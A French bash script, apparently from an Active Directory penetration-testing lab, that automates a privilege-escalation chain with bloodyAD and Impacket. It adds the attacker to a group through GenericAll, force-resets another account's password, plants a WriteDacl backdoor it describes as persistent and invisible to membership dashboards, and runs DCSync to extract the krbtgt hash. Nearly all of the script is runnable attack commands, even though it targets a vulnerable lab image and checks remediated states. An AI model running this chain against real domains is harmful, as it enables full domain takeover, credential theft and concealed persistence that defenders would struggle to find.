#!/usr/bin/env bash
#
# Phase 3.5 - Seconde voie vers le domaine : la chaine d'ACL.
#
# Cette voie n'emprunte rien a la precedente. Elle n'exploite aucune
# subtilite de protocole : uniquement des droits accordes a tort, du genre
# qu'un administrateur pose « pour depanner » et qu'il oublie.
#
#   saut 1  GenericAll sur un groupe          -> on s'y ajoute soi-meme
#   saut 2  ForceChangePassword sur un compte -> on le reinitialise sans
#                                                connaitre l'ancien
#   saut 3  WriteDacl sur un groupe privilegie-> on se donne le droit d'y entrer
#   saut 4  Droits de replication             -> secrets du domaine
#
# ATTENTION : contrairement aux phases precedentes, CE SCRIPT ECRIT DANS
# L'ANNUAIRE. Il ajoute une appartenance, reinitialise un mot de passe et
# pose deux entrees de controle d'acces. L'annuaire ne revient pas tout seul
# a son etat initial : il faut repartir de l'AMI 20-vulnerable avant toute
# mesure comparative.
#
# Usage :
#   ./05-acl-dcsync.sh
#   ETAT_LAB=30-corrige ./05-acl-dcsync.sh
#
cd "$(dirname "$0")" || exit 1
source ./00-commun.sh

banniere "Phase 3.5 : chaine d'ACL jusqu'a DCSync (etat $ETAT_LAB)"

preuves_init '06-acl' || exit 1
verifier_horloge || exit 1
verifier_outils bloodyAD secretsdump.py || {
    log 'bloodyAD ou Impacket absents, abandon.' ERR
    log 'Installation : sudo PIPX_HOME=/opt/pipx PIPX_BIN_DIR=/usr/local/bin \' ERR
    log '               pipx install bloodyAD' ERR
    exit 1
}

butin_charger
exiger_butin 'PIVOT_USER' 'PIVOT_PASS' || exit $?

PIVOT_USER="$(butin_lire 'PIVOT_USER')"
PIVOT_PASS="$(butin_lire 'PIVOT_PASS')"

GRP_SUPPORT='GG_Helpdesk'
GRP_ADMINS='GG_IT_Admins'
CIBLE_RESET='t.dubois'
NOUVEAU_MDP='Pfa-Lab-Dubois-2026!'

log "Point de depart : $PIVOT_USER, aucun privilege"
log ''
log "Ce script MODIFIE l'annuaire. Repartir de l'AMI 20-vulnerable avant" WARN
log 'toute mesure comparative.' WARN

# Raccourci : bloodyAD avec le compte pivot.
bad() { bloodyAD --host "$DC_IP" -d "$DOMAINE_FQDN" -u "$PIVOT_USER" -p "$PIVOT_PASS" "$@"; }

# --------------------------------------------------------------------------
# 0. Reconnaissance des droits
#
# Avant d'abuser d'un droit, il faut prouver qu'il existe. Cette enumeration
# est aussi un exercice de tri : la majorite de ce qu'elle rend n'est PAS une
# vulnerabilite, et les presenter comme des decouvertes decredibiliserait
# l'audit entier.
# --------------------------------------------------------------------------
log ''
log '--- 0. Objets inscriptibles par le compte pivot ---'

trace '10-bloodyad-writable' \
    bloodyAD --host "$DC_IP" -d "$DOMAINE_FQDN" \
        -u "$PIVOT_USER" -p "$PIVOT_PASS" \
        get writable --detail

log ''
log "A trier : les dizaines d'attributs inscriptibles sur son PROPRE objet"
log '-- telephone, code postal, photo -- ne sont pas des vulnerabilites. Ce'
log "sont les jeux de proprietes qu'Active Directory accorde a tout"
log 'utilisateur sur sa fiche depuis Windows 2000.'
pause_demo

# --------------------------------------------------------------------------
# Saut 1 : GenericAll sur le groupe de support
# --------------------------------------------------------------------------
log ''
log "--- Saut 1 : $PIVOT_USER s'ajoute a $GRP_SUPPORT ---"
log "Le controle total sur un groupe EQUIVAUT a l'appartenance : rien"
log "n'empeche le titulaire du droit de s'y inscrire lui-meme."

trace '12-saut1-ajout-groupe-support' \
    bloodyAD --host "$DC_IP" -d "$DOMAINE_FQDN" \
        -u "$PIVOT_USER" -p "$PIVOT_PASS" \
        add groupMember "$GRP_SUPPORT" "$PIVOT_USER"
CODE_SAUT1=$?

ECRAN_CLE=1   # etape cle de la video : le premier saut, prouve
trace '13-verification-membres-support' \
    bloodyAD --host "$DC_IP" -d "$DOMAINE_FQDN" \
        -u "$PIVOT_USER" -p "$PIVOT_PASS" \
        get object "$GRP_SUPPORT" --attr member

if [ $CODE_SAUT1 -ne 0 ]; then
    log ''
    log "Saut 1 refuse : $PIVOT_USER n'a plus GenericAll sur $GRP_SUPPORT." OK
    if [ "$ETAT_LAB" != '20-vulnerable' ]; then
        log "Sur $ETAT_LAB, C'EST LE RESULTAT ATTENDU : la chaine est coupee" OK
        log 'des son premier maillon.' OK
        ce_que_ca_prouve "L'ACE retiree : la chaine d'elevation ne demarre meme pas."
        exit 2
    fi
    log "Sur 20-vulnerable c'est anormal : verifie le scenario 2.3." WARN
    exit 1
fi

log "Dans la liste des membres, rien ne distingue l'intruse des titulaires" VULN
log 'legitimes.' VULN
ce_que_ca_prouve "Appartenance obtenue au groupe de support."
pause_demo

# --------------------------------------------------------------------------
# Saut 2 : ForceChangePassword
# --------------------------------------------------------------------------
log ''
log "--- Saut 2 : reinitialisation du mot de passe de $CIBLE_RESET ---"
log "La reinitialisation forcee n'est pas un « changement de mot de passe » :"
log "c'est le droit de reinitialiser SANS CONNAITRE L'ANCIEN. Parfaitement"
log "justifie pour un guichet de support -- le defaut n'est pas le droit,"
log "c'est son PERIMETRE, accorde sur le domaine entier au lieu d'une seule"
log "unite d'organisation."

trace '14-saut2-reset-mot-de-passe' \
    bloodyAD --host "$DC_IP" -d "$DOMAINE_FQDN" \
        -u "$PIVOT_USER" -p "$PIVOT_PASS" \
        set password "$CIBLE_RESET" "$NOUVEAU_MDP"
CODE_SAUT2=$?

if [ $CODE_SAUT2 -ne 0 ]; then
    log "Saut 2 refuse : le droit de reinitialisation a ete retire." OK
    [ "$ETAT_LAB" != '20-vulnerable' ] && {
        ce_que_ca_prouve "ForceChangePassword retire : le compte d'administration est hors d'atteinte."
        exit 2
    }
    exit 1
fi

# Verification : le nouveau mot de passe ouvre bien une session. Cette
# capture revele au passage que le controleur n'exige ni signature LDAP ni
# liaison de canal -- un resultat obtenu sans l'avoir cherche.
if command -v nxc >/dev/null 2>&1; then
    trace '15-verification-authentification' \
        nxc ldap "$DC_IP" -u "$CIBLE_RESET" -p "$NOUVEAU_MDP" -d "$DOMAINE_FQDN"
fi

butin_ecrire 'DUBOIS_USER' "$CIBLE_RESET"
butin_ecrire 'DUBOIS_PASS' "$NOUVEAU_MDP"
ce_que_ca_prouve "Un compte d'administration reseau est sous controle."
pause_demo

# --------------------------------------------------------------------------
# Saut 3 : WriteDacl
#
# DEFAUT DE CONCEPTION TROUVE PAR L'EXECUTION, conserve et documente.
# Le compte vise au saut 2 etait DEJA membre du groupe d'administration :
# le saut 3 tel qu'il avait ete concu est structurellement redondant.
# L'ajout echoue avec ERROR_MEMBER_IN_ALIAS.
#
# Le saut est restaure dans son interet demonstratif en accordant le controle
# total a un TIERS -- le compte pivot -- qui s'ajoute ensuite sous sa propre
# identite. Cette variante illustre ce qu'un attaquant fait reellement d'un
# tel droit : il DISSIMULE UN ACCES PERSISTANT dans le descripteur de
# securite. Si l'equipe de securite detecte le compte d'administration
# compromis et reinitialise son mot de passe, l'acces survit -- et il
# n'apparait dans aucun tableau de bord d'appartenances.
# --------------------------------------------------------------------------
log ''
log "--- Saut 3 : WriteDacl sur $GRP_ADMINS ---"
log "Le droit d'ecrire le descripteur de securite ne donne aucun acces au"
log 'groupe : il donne le droit de REECRIRE LA LISTE de qui y a acces.'

# Avec le compte reinitialise, on accorde le controle total au compte pivot.
trace '16-saut3-writedacl-porte-derobee' \
    bloodyAD --host "$DC_IP" -d "$DOMAINE_FQDN" \
        -u "$CIBLE_RESET" -p "$NOUVEAU_MDP" \
        add genericAll "$GRP_ADMINS" "$PIVOT_USER"
CODE_SAUT3=$?

if [ $CODE_SAUT3 -ne 0 ]; then
    log 'Saut 3 refuse : WriteDacl a ete retire.' OK
    [ "$ETAT_LAB" != '20-vulnerable' ] && {
        ce_que_ca_prouve "WriteDacl retire : plus de porte derobee dans le descripteur."
        exit 2
    }
    exit 1
fi

log 'Porte derobee posee dans le descripteur de securite du groupe.' VULN

trace '17-saut3-ajout-au-groupe-admins' \
    bloodyAD --host "$DC_IP" -d "$DOMAINE_FQDN" \
        -u "$PIVOT_USER" -p "$PIVOT_PASS" \
        add groupMember "$GRP_ADMINS" "$PIVOT_USER"

ce_que_ca_prouve "Appartenance au groupe d'administration, par une porte derobee persistante."
pause_demo

# --------------------------------------------------------------------------
# Saut 4 : DCSync
# --------------------------------------------------------------------------
log ''
log '--- Saut 4 : replication des secrets du domaine ---'
log "Avec son PROPRE mot de passe -- present dans un dictionnaire public de"
log "2009 -- $PIVOT_USER replique desormais les secrets du domaine."

ECRAN_LIGNES=8
ECRAN_CLE=1   # etape cle de la video : le secret krbtgt
trace '18-saut4-dcsync' \
    secretsdump.py -just-dc-user krbtgt \
        "$DOMAINE_FQDN/$PIVOT_USER:$PIVOT_PASS@$DC_IP"

KRBTGT_NT=$(grep -m1 '^krbtgt:' "$DOSSIER_PREUVES/18-saut4-dcsync.txt" 2>/dev/null | cut -d: -f4)

if [ -z "$KRBTGT_NT" ] || [ ${#KRBTGT_NT} -ne 32 ]; then
    log "La replication n'a pas abouti." WARN
    [ "$ETAT_LAB" != '20-vulnerable' ] && {
        log "Sur $ETAT_LAB, C'EST LE RESULTAT ATTENDU : les droits de" OK
        log 'replication ont ete retires du groupe.' OK
        ce_que_ca_prouve "DCSync refuse : les droits de replication ont ete retires."
        exit 2
    }
    exit 1
fi

log ''
log "Condensat NT de krbtgt : $KRBTGT_NT" VULN

# --------------------------------------------------------------------------
# Validation croisee
# --------------------------------------------------------------------------
ANCIEN="$(butin_lire 'KRBTGT_NT')"

log ''
log '--- Validation croisee des deux voies ---'

if [ -n "$ANCIEN" ]; then
    if [ "$ANCIEN" = "$KRBTGT_NT" ]; then
        log "Le condensat obtenu par la chaine d'ACL est IDENTIQUE, au" VULN
        log "caractere pres, a celui obtenu par l'abus de delegation." VULN
        log ''
        log "Ce n'est pas une redite. Les deux voies sont techniquement sans"
        log 'rapport : la premiere exploite une faiblesse du PROTOCOLE'
        log 'Kerberos, la seconde une faiblesse de GESTION DES DROITS.'
        log "Qu'elles aboutissent au meme resultat prouve que celui-ci n'est"
        log "l'artefact d'aucune des deux -- et surtout, que CORRIGER UNE"
        log 'SEULE DES DEUX NE PROTEGE PAS LE DOMAINE.'
        ce_que_ca_prouve "Deux voies independantes, le meme secret : la preuve se valide elle-meme."
    else
        log 'Les deux voies rendent des condensats DIFFERENTS.' ERR
        log 'krbtgt a-t-il ete reinitialise entre les deux phases ?' ERR
    fi
else
    log "La voie de la delegation n'a pas ete jouee : pas de comparaison." WARN
    butin_ecrire 'KRBTGT_NT' "$KRBTGT_NT"
fi

DOMAIN_SID=$(grep -m1 -oE 'S-1-5-21-[0-9]+-[0-9]+-[0-9]+' \
             "$DOSSIER_PREUVES/18-saut4-dcsync.txt" 2>/dev/null)
[ -n "$DOMAIN_SID" ] && butin_ecrire 'DOMAIN_SID' "$DOMAIN_SID"
butin_ecrire 'VOIE_ACL' 'reussie'

# --------------------------------------------------------------------------
log ''
log '--- Bilan ---'
log 'Domaine compromis une seconde fois, par un chemin independant.' VULN
log ''
log "Preuves : $DOSSIER_PREUVES"
log ''
log "L'annuaire a ete MODIFIE. Avant toute mesure comparative, relancer" WARN
log 'une instance depuis ami-0776ebb2558d996a3.' WARN
